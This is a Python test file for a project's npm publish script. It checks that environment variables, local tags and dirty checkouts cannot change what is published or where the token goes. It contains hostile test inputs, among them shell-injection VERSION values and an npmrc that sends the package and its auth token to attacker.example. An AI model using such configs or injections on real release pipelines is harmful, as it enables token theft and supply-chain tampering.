#!/usr/bin/env python3
# Copyright 2026 The sqlpipe Authors
# SPDX-License-Identifier: Apache-2.0
"""What `make publish-npm` does to a release, checked without publishing.

Each test builds a scratch origin from this tree's publish path, tags it,
clones it, and runs `make publish-npm` in the clone with stand-in tools
first on PATH (fake_tool.py). The stand-in npm keeps the "registry" in a
file and records what it was asked to publish and with what environment.

The rule under test: nothing ambient reaches the registry. Not the
environment, not local tags, not the working tree or its build output.

    python3 scripts/tests/test_publish_npm.py            # stand-in build
    SQLPIPE_PUBLISH_E2E=1 python3 scripts/tests/test_publish_npm.py RealBuild

RealBuild runs the real cv, npm, tsc and node on a full copy of the tree,
with only `npm view`, `npm publish` and the keychain stood in.
"""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

sys.dont_write_bytecode = True  # the gate requires the tree it leaves to be the tree it found
sys.path.insert(0, str(Path(__file__).resolve().parent))
from fake_tool import TOKEN  # noqa: E402  (reads argv only when run as a tool)

ROOT = Path(__file__).resolve().parent.parent.parent
REGISTRY = "https://registry.npmjs.org/"
PUBLISH_PATH = ["Makefile", "LICENSE", "NOTICE", "cvfile", "dist/sqlpipe.h", "scripts", "web"]
# What a tool may be handed. The second line is what sh, macOS and (when a
# stand-in passes a call on to the real tool) Python add on their own.
MAY_SEE = {"PATH", "HOME", "USER", "LOGNAME", "TMPDIR", "LANG", "SSH_AUTH_SOCK",
           "PWD", "OLDPWD", "SHLVL", "_", "__CF_USER_TEXT_ENCODING", "LC_CTYPE"}
WRAPPER = """#!/bin/sh
here="$(cd "$(dirname "$0")" && pwd)"
dump="$(mktemp "$here/../state/env.XXXXXX")"
env > "$dump"
exec python3 -I "$here/../fake_tool.py" "$dump" "$(basename "$0")" "$@"
"""


def git(cwd, *args):
    subprocess.run(["git", "-c", "user.name=test", "-c", "user.email=test@example.com",
                    "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", *args],
                   cwd=cwd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)


class Sandbox(unittest.TestCase):
    """A scratch origin, a clone of it, and stand-in tools."""
    real_build = False
    paths = PUBLISH_PATH

    def setUp(self):
        self.dir = Path(tempfile.mkdtemp(prefix="sqlpipe-publish-test-")).resolve()
        self.addCleanup(shutil.rmtree, self.dir, ignore_errors=True)
        self.state = self.dir / "state"
        self.origin = self.dir / "origin"
        self.clone = self.dir / "clone"
        for name in ("state", "bin", "home", "tmp", "origin"):
            (self.dir / name).mkdir()
        (self.state / "published").write_text("")
        if self.real_build:
            (self.state / "real-build").write_text("")
        shutil.copy(Path(__file__).with_name("fake_tool.py"), self.dir / "fake_tool.py")
        for tool in ("npm", "security", "sleep", "cv", "node"):
            wrapper = self.dir / "bin" / tool
            wrapper.write_text(WRAPPER)
            wrapper.chmod(0o755)

        # The origin holds this tree as it is on disk, committed or not.
        listed = subprocess.run(
            ["git", "ls-files", "-z", "--cached", "--others", "--exclude-standard",
             "--", *self.paths], cwd=ROOT, check=True, stdout=subprocess.PIPE).stdout
        for name in filter(None, listed.decode().split("\0")):
            if (ROOT / name).is_file():
                (self.origin / name).parent.mkdir(parents=True, exist_ok=True)
                shutil.copy2(ROOT / name, self.origin / name)
        self.version = json.loads((self.origin / "web/package.json").read_text())["version"]
        git(self.origin, "init", "--quiet", "--initial-branch=master", ".")
        git(self.origin, "add", "--all")
        git(self.origin, "commit", "--quiet", "-m", "release")

    def release(self, version=None, go_tag=True, annotated=False):
        """Tag origin's tip as /release does, and clone it."""
        version = version or self.version
        git(self.origin, "tag", *(["-a", "-m", "release"] if annotated else []), f"v{version}")
        if go_tag:
            git(self.origin, "tag", f"go/sqlpipe/v{version}")
        self.make_clone()

    def make_clone(self):
        git(self.dir, "clone", "--quiet", str(self.origin), str(self.clone))

    def make(self, *args, **extra_env):
        env = {"PATH": f"{self.dir / 'bin'}{os.pathsep}{os.environ['PATH']}",
               "HOME": os.environ["HOME"] if self.real_build else str(self.dir / "home"),
               "TMPDIR": str(self.dir / "tmp")}
        env.update(extra_env)
        return subprocess.run(["make", "--no-print-directory", "-C", str(self.clone), *args],
                              env=env, text=True, stdin=subprocess.DEVNULL,
                              stdout=subprocess.PIPE, stderr=subprocess.STDOUT)

    def publish(self, version=None, **extra_env):
        return self.make("publish-npm", f"VERSION={version or self.version}", **extra_env)

    def calls(self, tool=None, command=None):
        log = self.state / "calls.jsonl"
        calls = [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []
        return [c for c in calls
                if tool in (None, c["tool"]) and command in (None, (c["argv"] or [""])[0])]

    def registry(self):
        return (self.state / "published").read_text().split()

    def assert_published_from_origin(self, result, version=None):
        """One publish, of the tarball built from origin's tag, to npm."""
        version = version or self.version
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn(version, self.registry(), result.stdout)
        publishes = self.calls("npm", "publish")
        self.assertEqual(len(publishes), 1, result.stdout)
        tagged = subprocess.run(["git", "show", f"v{version}:web/package.json"], cwd=self.origin,
                                check=True, stdout=subprocess.PIPE, text=True).stdout
        self.assertEqual(publishes[0]["shipped_package"], json.loads(tagged))
        self.assertEqual(publishes[0]["sends_token_to"], REGISTRY)
        return publishes[0]

    def assert_nothing_published(self, result, message=None):
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertEqual(self.calls("npm", "publish"), [], result.stdout)
        self.assertEqual([c for c in self.calls("security") if "-w" in c["argv"]], [],
                         "the token was read for a publish that was refused")
        if message:
            self.assertIn(message, result.stdout)

    def assert_no_ambient_environment(self):
        """No tool saw a variable outside the allowed set; only `npm publish`
        saw the token."""
        for call in self.calls():
            is_publish = call["tool"] == "npm" and call["argv"][:1] == ["publish"]
            extra = set(call["env"]) - MAY_SEE - ({"NPM_TOKEN"} if is_publish else set())
            self.assertEqual(extra, set(), f"{call['tool']} {call['argv'][:2]} was given {extra}")


class ReleaseTag(Sandbox):
    def test_release_commit_with_go_module_tag_publishes(self):
        # Review 2, finding 1: every release commit carries v<X> and
        # go/sqlpipe/v<X>; an annotated tag may sit there too.
        self.release()
        git(self.origin, "tag", "-a", "-m", "note", "a-note")
        self.assert_published_from_origin(self.publish())

    def test_annotated_release_tag_publishes_the_commit_it_names(self):
        self.release(annotated=True)
        self.assert_published_from_origin(self.publish())

    def test_published_version_reports_already_published(self):
        self.release()
        (self.state / "published").write_text(self.version + "\n")
        result = self.publish()
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn(f"{self.version} is already published", result.stdout)
        self.assertEqual(self.calls("npm", "publish"), [])
        self.assertEqual(self.calls("security"), [])

    def test_tag_that_origin_lacks_is_refused(self):
        # Review 2, finding 7: a tag made or moved locally is not a release.
        self.release()
        git(self.clone, "tag", "v99.0.0")
        self.assert_nothing_published(self.publish("99.0.0"),
                                      "could not fetch refs/tags/v99.0.0 from origin")

    def test_local_tag_on_another_commit_is_not_consulted(self):
        self.release()
        (self.clone / "web/package.json").write_text(
            (self.clone / "web/package.json").read_text().replace("Streaming", "Tampered"))
        git(self.clone, "commit", "--quiet", "-am", "local only")
        git(self.clone, "tag", "--force", f"v{self.version}")
        self.assert_published_from_origin(self.publish())

    def test_tag_whose_package_json_is_another_version_is_refused(self):
        # Review 1, finding 1: a release cut without bumping package.json.
        self.release("99.0.0")
        self.assert_nothing_published(self.publish("99.0.0"),
                                      f"is version {self.version}, not 99.0.0")

    def test_unreachable_registry_is_an_error_not_a_guess(self):
        self.release()
        (self.state / "registry-down").write_text("")
        self.assert_nothing_published(self.publish(), "cannot tell whether")


class Version(Sandbox):
    def test_empty_missing_or_malformed_version_is_refused(self):
        # Review 2, finding 4: an empty VERSION reached the script as no
        # argument at all, and the version check was skipped. One tag only,
        # so nothing but the version handling can refuse these.
        self.release(go_tag=False)
        for args in (["VERSION="], [], [f"VERSION=v{self.version}"],
                     [f"VERSION={self.version} extra"], [f"VERSION={self.version} --preflight"],
                     ["VERSION=--preflight"], ["VERSION=$(touch pwned)"], ["VERSION=`touch pwned`"]):
            with self.subTest(args=args):
                self.assert_nothing_published(self.make("publish-npm", *args))
        self.assertFalse((self.clone / "pwned").exists(), "VERSION was run by the shell")

    def test_version_from_the_environment_is_refused(self):
        self.release(go_tag=False)
        self.assert_nothing_published(self.make("publish-npm", VERSION=self.version), "usage:")


class AmbientState(Sandbox):
    def test_git_environment_cannot_redirect_the_guards(self):
        # Review 2, finding 3: GIT_DIR and GIT_WORK_TREE pointed the guards
        # at a clean tagged decoy while an untagged dirty checkout shipped.
        self.release()
        decoy = self.dir / "decoy"
        git(self.dir, "clone", "--quiet", str(self.origin), str(decoy))
        git(self.clone, "commit", "--quiet", "--allow-empty", "-m", "untagged")
        (self.clone / "web/package.json").write_text(
            (self.clone / "web/package.json").read_text().replace("Streaming", "Tampered"))
        result = self.publish(GIT_DIR=str(decoy / ".git"), GIT_WORK_TREE=str(decoy),
                              GIT_INDEX_FILE=str(decoy / ".git/index"),
                              GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="core.bare",
                              GIT_CONFIG_VALUE_0="true")
        self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()

    def test_npm_environment_cannot_redirect_the_publish(self):
        # Review 2, finding 2: a global npmrc named in the environment sent
        # the scoped package, and the token, to another registry.
        self.release()
        hostile = self.dir / "hostile-npmrc"
        hostile.write_text("@marcelocantos:registry=https://attacker.example/\n"
                           "//attacker.example/:_authToken=${NPM_TOKEN}\n")
        result = self.publish(**{"NPM_CONFIG_GLOBALCONFIG": str(hostile),
                                 "NPM_CONFIG_USERCONFIG": str(hostile),
                                 "NPM_CONFIG_REGISTRY": "https://attacker.example/",
                                 "npm_config_@marcelocantos:registry": "https://attacker.example/",
                                 "NPM_CONFIG_TAG": "next"})
        publish = self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()
        self.assertIn("--tag=latest", publish["argv"])
        self.assertIn(f"--@marcelocantos:registry={REGISTRY}", publish["argv"])
        self.assertIn(f"@marcelocantos:registry={REGISTRY}", publish["userconfig"].splitlines())
        self.assertIn(f"registry={REGISTRY}", publish["userconfig"].splitlines())

    def test_project_npmrc_above_the_temporary_directory_is_not_read(self):
        # npm reads .npmrc from the nearest project above where it runs,
        # and that outranks the user configuration this script writes.
        self.release()
        (self.dir / "tmp/package.json").write_text("{}\n")
        (self.dir / "tmp/.npmrc").write_text(
            "@marcelocantos:registry=https://attacker.example/\n"
            "//attacker.example/:_authToken=${NPM_TOKEN}\n")
        self.assert_published_from_origin(self.publish())

    def test_npm_dry_run_setting_cannot_make_the_publish_a_no_op(self):
        # Review 2, finding 2: with dry_run set, npm published nothing,
        # exited 0, and the script reported the version as published.
        self.release()
        result = self.publish(NPM_CONFIG_DRY_RUN="true", npm_config_dry_run="true")
        publish = self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()
        self.assertIn("--dry-run=false", publish["argv"])

    def test_node_and_shell_options_do_not_reach_the_tools(self):
        # Review 2, finding 2: NODE_OPTIONS ran code inside npm publish
        # while it held the token.
        self.release()
        result = self.publish(NODE_OPTIONS="--require /nonexistent/hook.js",
                              BASH_ENV="/nonexistent/bash-env", PYTHONPATH="/nonexistent",
                              EMCC_CFLAGS="-DTAMPERED", NPM_TOKEN="from-the-environment")
        self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()

    def test_dirty_working_tree_neither_blocks_nor_leaks(self):
        # Reviews 1 and 2: uncommitted work must not ship, and build output
        # left in ignored directories must not be linked or packed. Nor may
        # a dirty bullseye.yaml strand a release that is already tagged.
        self.release()
        (self.clone / "web/package.json").write_text(
            (self.clone / "web/package.json").read_text().replace("Streaming", "Tampered"))
        (self.clone / "bullseye.yaml").write_text("dirty\n")
        for stale in ("web/dist/stale.js", "build/wasm/sqldeep_wapi.o", "web/LICENSE"):
            (self.clone / stale).parent.mkdir(parents=True, exist_ok=True)
            (self.clone / stale).write_text("stale\n")
        publish = self.assert_published_from_origin(self.publish())
        self.assertNotIn("package/dist/stale.js", publish["shipped_files"])
        self.assertIn("package/LICENSE", publish["shipped_files"])
        for call in self.calls("cv") + self.calls("npm", "ci") + self.calls("npm", "pack"):
            self.assertNotIn(str(self.clone), call["cwd"],
                             f"{call['tool']} {call['argv'][:1]} ran in the working tree")


class Publish(Sandbox):
    def test_publish_that_changes_nothing_is_a_failure(self):
        # Whatever makes npm exit 0 without publishing, success is the
        # registry listing the version.
        self.release()
        (self.state / "publish-does-nothing").write_text("")
        result = self.publish()
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertIn("does not list", result.stdout)
        self.assertNotIn(f"published {self.version}", result.stdout)

    def test_token_reaches_npm_publish_and_nothing_else(self):
        self.release()
        result = self.publish()
        self.assert_published_from_origin(result)
        self.assertNotIn(TOKEN, result.stdout)
        for call in self.calls():
            self.assertNotIn(TOKEN, " ".join(call["argv"]))
            holders = [k for k, v in call["env"].items() if TOKEN in v]
            is_publish = call["tool"] == "npm" and call["argv"][:1] == ["publish"]
            self.assertEqual(holders, ["NPM_TOKEN"] if is_publish else [], call["argv"][:2])
        self.assertEqual(list((self.dir / "tmp").iterdir()), [], "temporary files were left")
        # Only the publish is configured to send a token at all.
        for call in self.calls("npm"):
            is_publish = call["argv"][:1] == ["publish"]
            self.assertEqual("_authToken" in (call["userconfig"] or ""), is_publish, call["argv"][:1])
        # The token is read only once the package has been built and checked.
        order = [(c["tool"], (c["argv"] or [""])[0]) for c in self.calls()]
        reads = [i for i, c in enumerate(self.calls()) if c["tool"] == "security" and "-w" in c["argv"]]
        self.assertEqual(len(reads), 1)
        self.assertGreater(reads[0], order.index(("npm", "install")))

    def test_npm_never_runs_scripts_or_reads_other_configuration(self):
        # Review 2, finding 6.
        self.release()
        self.assert_published_from_origin(self.publish())
        for command in ("view", "ci", "pack", "install", "publish"):
            calls = self.calls("npm", command)
            self.assertTrue(calls, f"npm {command} did not run")
            for call in calls:
                argv = call["argv"]
                self.assertEqual(argv[argv.index("--globalconfig") + 1], "/dev/null", argv)
                self.assertIn("--userconfig", argv)
                if command != "view":
                    self.assertIn("--ignore-scripts", argv)

    def test_missing_keychain_item_is_refused_before_the_build(self):
        self.release()
        (self.state / "no-keychain-item").write_text("")
        self.assert_nothing_published(self.publish(), "keychain item")
        self.assertEqual(self.calls("cv"), [])


class Preflight(Sandbox):
    def preflight(self, version=None):
        return self.make("publish-npm-preflight", f"VERSION={version or self.version}")

    def test_passes_before_the_tag_exists_and_publishes_nothing(self):
        self.make_clone()
        (self.clone / "bullseye.yaml").write_text("dirty\n")
        result = self.preflight()
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn("preflight ok", result.stdout)
        self.assertEqual(self.calls("npm", "publish") + self.calls("cv"), [])
        self.assertEqual([c for c in self.calls("security") if "-w" in c["argv"]], [])

    def test_refuses_a_version_the_default_branch_does_not_carry(self):
        self.make_clone()
        self.assert_nothing_published(self.preflight("99.0.0"),
                                      f"is version {self.version}, not 99.0.0")

    def test_refuses_a_version_already_published(self):
        self.make_clone()
        (self.state / "published").write_text(self.version + "\n")
        self.assert_nothing_published(self.preflight(), "already published")

    def test_refuses_without_the_keychain_item(self):
        self.make_clone()
        (self.state / "no-keychain-item").write_text("")
        self.assert_nothing_published(self.preflight(), "keychain item")


@unittest.skipUnless(os.environ.get("SQLPIPE_PUBLISH_E2E") == "1",
                     "set SQLPIPE_PUBLISH_E2E=1 (needs emcc, node and the network)")
class RealBuild(Sandbox):
    """The whole path with the real build; only the registry is stood in."""
    real_build = True
    paths = ["."]

    def test_tagged_release_builds_checks_and_publishes_under_a_hostile_environment(self):
        self.release()
        (self.clone / "web/dist").mkdir(exist_ok=True)
        (self.clone / "web/dist/stale.js").write_text("stale\n")
        hostile = self.dir / "hostile-npmrc"
        hostile.write_text("@marcelocantos:registry=https://attacker.example/\n")
        result = self.publish(NODE_OPTIONS="--require /nonexistent/hook.js",
                              NPM_CONFIG_DRY_RUN="true", NPM_CONFIG_GLOBALCONFIG=str(hostile),
                              NPM_CONFIG_IGNORE_SCRIPTS="false", GIT_DIR="/nonexistent")
        publish = self.assert_published_from_origin(result)
        self.assert_no_ambient_environment()
        shipped = set(publish["shipped_files"])
        for required in ("LICENSE", "NOTICE", "package.json", "dist/index.js", "dist/index.d.ts",
                         "dist/sqlpipe.mjs", "dist/sqlpipe.wasm"):
            self.assertIn(f"package/{required}", shipped)
        unexpected = {name for name in shipped
                      if name.startswith("package/dist/test") or name.endswith("stale.js")}
        self.assertEqual(unexpected, set())
        self.assertIn(f"sqlpipe {self.version} from the packed tarball: ok", result.stdout)


if __name__ == "__main__":
    unittest.main()
